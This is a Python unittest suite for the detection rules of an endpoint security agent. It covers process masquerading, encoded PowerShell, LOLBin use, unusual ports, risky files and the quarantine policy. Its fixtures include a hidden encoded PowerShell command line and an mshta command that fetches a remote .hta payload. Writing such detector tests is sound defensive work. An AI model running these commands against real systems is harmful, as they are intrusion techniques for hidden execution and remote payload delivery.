import os
import sys
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from thertix_agent.detectors import (  # noqa: E402
    apply_policy,
    check_connection,
    check_file,
    check_process,
    should_quarantine,
)
from thertix_agent.models import Detection, FileInfo, NetConn, ProcessInfo  # noqa: E402

CFG = {
    "agent": {"watch_folders": ["Downloads", "Desktop", "Documents", "Temp"], "quarantine_min_severity": "high"},
    "detection": {
        "disabled_rules": [],
        "severity_overrides": {},
        "allowed_ports": [80, 443, 53],
        "trusted_processes": ["chrome.exe"],
        "max_file_bytes": 0,
    },
}


def ids(detections):
    return sorted(d.rule_id for d in detections)


class ProcessTests(unittest.TestCase):
    def test_masquerade_is_critical(self):
        proc = ProcessInfo(pid=1, name="svchost.exe", exe_path=r"C:\Users\Public\svchost.exe")
        found = check_process(proc, CFG)
        self.assertIn("proc_masquerade", ids(found))
        masq = [d for d in found if d.rule_id == "proc_masquerade"][0]
        self.assertEqual(masq.severity, "critical")

    def test_real_system_process_is_quiet(self):
        proc = ProcessInfo(pid=2, name="svchost.exe", exe_path=r"C:\Windows\System32\svchost.exe",
                           cmdline="svchost.exe -k netsvcs")
        self.assertEqual(check_process(proc, CFG), [])

    def test_process_from_temp(self):
        proc = ProcessInfo(pid=3, name="update.exe",
                           exe_path=r"C:\Users\Ibrahim\AppData\Local\Temp\update.exe")
        self.assertIn("proc_unusual_path", ids(check_process(proc, CFG)))

    def test_encoded_powershell(self):
        proc = ProcessInfo(pid=4, name="powershell.exe",
                           exe_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                           cmdline="powershell -nop -w hidden -enc SQBFAFgAIABOAGUAdwAtAE8AYgBqAGUAYwB0AA==")
        self.assertIn("proc_encoded_powershell", ids(check_process(proc, CFG)))

    def test_plain_powershell_is_quiet(self):
        proc = ProcessInfo(pid=5, name="powershell.exe",
                           exe_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                           cmdline="powershell -NoProfile -Command Get-Date")
        self.assertEqual(check_process(proc, CFG), [])

    def test_lolbin_remote_payload(self):
        proc = ProcessInfo(pid=6, name="mshta.exe", exe_path=r"C:\Windows\System32\mshta.exe",
                           cmdline='mshta.exe "http://198.51.100.9/x.hta"')
        self.assertIn("proc_lolbin", ids(check_process(proc, CFG)))


class NetworkTests(unittest.TestCase):
    def test_unusual_port_from_normal_process(self):
        conn = NetConn(pid=10, remote_host="203.0.113.5", remote_port=4444, state="ESTABLISHED",
                       process_name="code.exe", process_path=r"C:\Program Files\Microsoft VS Code\Code.exe")
        found = check_connection(conn, None, CFG)
        self.assertEqual(ids(found), ["net_unusual_port"])

    def test_unusual_port_from_temp_process_is_high(self):
        conn = NetConn(pid=11, remote_host="203.0.113.5", remote_port=4444, state="ESTABLISHED",
                       process_name="x.exe", process_path=r"C:\Users\Me\AppData\Local\Temp\x.exe")
        found = check_connection(conn, None, CFG)
        self.assertEqual(ids(found), ["net_unusual_process"])
        self.assertEqual(found[0].severity, "high")

    def test_web_port_is_ignored(self):
        conn = NetConn(pid=12, remote_host="142.250.1.1", remote_port=443, state="ESTABLISHED",
                       process_name="chrome.exe", process_path=r"C:\Program Files\Google\Chrome\chrome.exe")
        self.assertEqual(check_connection(conn, None, CFG), [])


class FileTests(unittest.TestCase):
    def test_double_extension(self):
        info = FileInfo(path=r"C:\Users\Me\Downloads\invoice.pdf.exe", name="invoice.pdf.exe", ext=".exe")
        self.assertIn("file_double_extension", ids(check_file(info, CFG)))

    def test_executable_in_downloads(self):
        info = FileInfo(path=r"C:\Users\Me\Downloads\setup.exe", name="setup.exe", ext=".exe")
        self.assertIn("file_executable_in_user_folder", ids(check_file(info, CFG)))

    def test_script_dropped_while_browser_runs(self):
        info = FileInfo(path=r"C:\Users\Me\Downloads\run.bat", name="run.bat", ext=".bat")
        self.assertIn("file_browser_dropped_script", ids(check_file(info, CFG, browser_running=True)))
        self.assertNotIn("file_browser_dropped_script", ids(check_file(info, CFG, browser_running=False)))

    def test_macro_document(self):
        info = FileInfo(path=r"C:\Users\Me\Documents\q3.xlsm", name="q3.xlsm", ext=".xlsm")
        self.assertIn("file_macro_document", ids(check_file(info, CFG)))

    def test_plain_pdf_is_quiet(self):
        info = FileInfo(path=r"C:\Users\Me\Downloads\statement.pdf", name="statement.pdf", ext=".pdf")
        self.assertEqual(check_file(info, CFG), [])


class PolicyTests(unittest.TestCase):
    def test_disabled_rule_is_dropped(self):
        cfg = {"detection": {"disabled_rules": ["file_macro_document"], "severity_overrides": {}}}
        det = Detection(rule_id="file_macro_document", severity="low", subject="a.xlsm")
        self.assertEqual(apply_policy([det], cfg), [])

    def test_severity_override(self):
        cfg = {"detection": {"disabled_rules": [], "severity_overrides": {"file_macro_document": "critical"}}}
        det = Detection(rule_id="file_macro_document", severity="low", subject="a.xlsm")
        out = apply_policy([det], cfg)
        self.assertEqual(out[0].severity, "critical")

    def test_quarantine_never_touches_program_files(self):
        det = Detection(rule_id="file_double_extension", severity="critical",
                        subject="x", file_path=r"C:\Program Files\App\evil.exe")
        self.assertFalse(should_quarantine(det, CFG))

    def test_quarantine_respects_threshold(self):
        det = Detection(rule_id="file_macro_document", severity="low", subject="x",
                        file_path=os.path.abspath(__file__))
        self.assertFalse(should_quarantine(det, CFG))
        det.severity = "high"
        self.assertTrue(should_quarantine(det, CFG))


if __name__ == "__main__":
    unittest.main()
